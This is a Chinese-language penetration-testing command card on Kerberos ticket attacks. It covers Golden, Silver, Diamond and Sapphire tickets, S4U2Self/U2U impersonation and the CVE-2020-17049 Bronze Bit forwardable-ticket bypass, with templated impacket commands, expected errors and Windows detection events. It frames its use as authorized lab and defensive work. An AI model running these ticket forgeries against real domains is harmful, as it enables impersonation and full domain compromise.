# Diamond/Sapphire 与 U2U/Bronze Bit（R-LAT-15）

- 服务：Kerberos KDC/TGS、TGT PAC 改写与 S4U2Self/U2U ｜ 端口：88/tcp、88/udp ｜ 动作：检查委派与票据、申请金票/银票、克隆票据、检查 PAC 与可转发性 ｜ 工具：`impacket-getST`、`impacket-ticketer`、`impacket-describeTicket`、`klist` ｜ 适用系统与版本：Kali GNU/Linux Rolling（Impacket 0.13.1、MIT Kerberos 客户端） ｜ 前提：仅限明确授权的 AD 靶场；已取得授权账号哈希/AES Key 或允许克隆的票据；域控时间同步、KDC 可达并已登记回滚方式 ｜ 占位符：`<DOMAIN>`、`<DOMAIN_SID>`、`<TARGET_USER>`、`<USER>`、`<NTHASH>`、`<AES_KEY>`、`<DC_IP>`、`<SPN>`、`<TICKET_FILE>`、`<CCACHE_FILE>` ｜ 证据状态：文档核对

## 票据申请与 PAC 检查

`impacket-ticketer -domain <DOMAIN> -domain-sid <DOMAIN_SID> -nthash <NTHASH> -user-id 500 -groups 512,513,520 <TARGET_USER>`
条件：仅在授权 AD 靶场中、已取得 krbtgt NTHASH 且明确决定验证 Golden Ticket 时使用。
作用：以 `-domain`、`-domain-sid`、`-nthash`、`-user-id` 与 `-groups` 构造 TGT，省略 `-spn` 时默认生成 Golden Ticket 并写入当前目录的 ccache。

`impacket-ticketer -domain <DOMAIN> -domain-sid <DOMAIN_SID> -spn <SPN> -nthash <NTHASH> <TARGET_USER>`
条件：已取得目标服务账号 NTHASH、明确 SPN 与授权靶场时使用。
作用：提供 `-spn` 时生成 Silver Ticket；`-nthash` 为目标服务的密钥，`<TARGET_USER>` 是票据主体，不能把银票结果当成整域权限。

`impacket-ticketer -domain <DOMAIN> -domain-sid <DOMAIN_SID> -request -user <USER> -hashes :<NTHASH> -dc-ip <DC_IP> <TARGET_USER>`
条件：允许向 KDC 申请真实票据、仅需克隆并修改指定字段，且 `<USER>` 有请求权限时使用。
作用：`-request` 让工具向 KDC 请求并克隆 `<USER>` 的票据，再按指定主体与字段改写；`-user` 指定请求身份，`-pending` 不是本命令选项。

`impacket-getST -spn <SPN> -impersonate <TARGET_USER> -u2u -hashes :<NTHASH> -dc-ip <DC_IP> <DOMAIN>/<USER>`
条件：已确认目标允许 S4U2Self/U2U，且授权验证 Sapphire PAC 提取或 U2U 路径时使用。
作用：`-impersonate` 触发 S4U2Self 模拟 `<TARGET_USER>`，`-u2u` 请求用户到用户票据，用于观察目标对 PAC 与 U2U 的处理。

`impacket-getST -spn <SPN> -impersonate <TARGET_USER> -force-forwardable -hashes :<NTHASH> -dc-ip <DC_IP> <DOMAIN>/<USER>`
条件：仅在已打补丁/未打补丁的授权靶场中研究 CVE-2020-17049 的可转发性行为时使用。
作用：`-impersonate` 请求 S4U2Self 服务票，`-force-forwardable` 尝试把该票据标记为可转发；已修复域控会拒绝把受保护账号票据变为可转发。

`impacket-describeTicket <TICKET_FILE>`
条件：已取得 ccache 或 kirbi 票据文件、需要静态核对主体、SPN、有效期与 PAC 字段时使用。
作用：解析 `<TICKET_FILE>` 的票据字段并显示加密部分与 PAC 内容；配合 `-u`、`-d`、`-s`、`--rc4`、`--aes` 或 `--asrep-key` 可核对解密与 UnPAC-the-Hash 场景。

`KRB5CCNAME=<CCACHE_FILE> klist`
条件：已将票据写入 `<CCACHE_FILE>`、需要确认本机 Kerberos 缓存主体和有效期时使用。
作用：让当前命令只读取指定 ccache，不依赖默认临时票据缓存文件。

判读：委派与票据类型定义见 [委派查询](../../../../../身份权限/凭据获取与身份攻击/命令卡/身份命令卡/委派查询.md)，票据申请与转换见 [票据申请与转换](../../../../../身份权限/凭据获取与身份攻击/命令卡/身份命令卡/票据申请与转换.md)，域内攻击命令见 [Kerberos 攻击命令](../Windows横向/Kerberos攻击命令.md)。

## 预期输出与失败分支

- 命令输出 `Saving ticket in ...` 或生成 `.ccache`：票据请求成功；仍需用 `describeTicket` 与 `klist` 核对主体、SPN、有效期及 PAC，不能只看文件存在。
- `KDC_ERR_BADOPTION`、`KDC_ERR_POLICY` 或 `KDC_ERR_S_PRINCIPAL_UNKNOWN`：目标禁用委派、受保护用户拒绝票证转换、SPN 不存在或客户端时钟偏差过大；按错误码修正目标或时间，不要反复盲目重试。
- `-force-forwardable` 被拒绝或票据仍显示不可转发：域控已修复 CVE-2020-17049 或目标账号受保护，属于防护生效。
- `describeTicket` 显示 PAC 为空、校验失败或无法解密：票据类型、密钥、盐或加密类型不匹配；不要把解析失败当作票据有效。
- Golden/Silver 或克隆票据仅适用于授权靶场，退出前删除本机生成的 ccache/kirbi，并确认没有遗留 Kerberos 会话。

## 对应检测观测

- 域控：4768/4769/4770（TGT/TGS/票据续订）、4771（Kerberos 预认证失败）、4768 中异常客户端地址、加密类型或主体来源；对比正常用户基线与票据请求频率。
- 票据内容：异常 PAC 组/用户 ID、异常 SPN、非预期 TGT/TGS 生命周期、同一身份短时间申请多个服务票据。
- 主机端：4624 登录类型 3 的 Kerberos 认证、4648 显式凭据登录、事件日志中的服务访问与安全上下文变化。
- 流量：KDC 88/tcp/udp 中异常 AS-REQ/TGS-REQ、票据大小变化与内网主机直接访问域控；结合 [横向检测映射](../../检测映射.md) 与 [Sigma 规则](../../../../../检测响应/Sigma规则/README.md) 判读。

## 来源与许可

- 本机核对 Kali GNU/Linux Rolling 中 Impacket 0.13.1 的 `impacket-ticketer -h`、`impacket-getST -h`、`impacket-describeTicket -h` 与 `klist` 帮助；未在真实域控建立 Golden/Silver/Sapphire 票据会话。
- 票据与 PAC 语义参考 MIT Kerberos 文档及 Impacket 上游实现；CVE-2020-17049 补丁语义参考 Microsoft Security Response Center 公告；Impacket 与 MIT Kerberos 按各自开源许可执行。
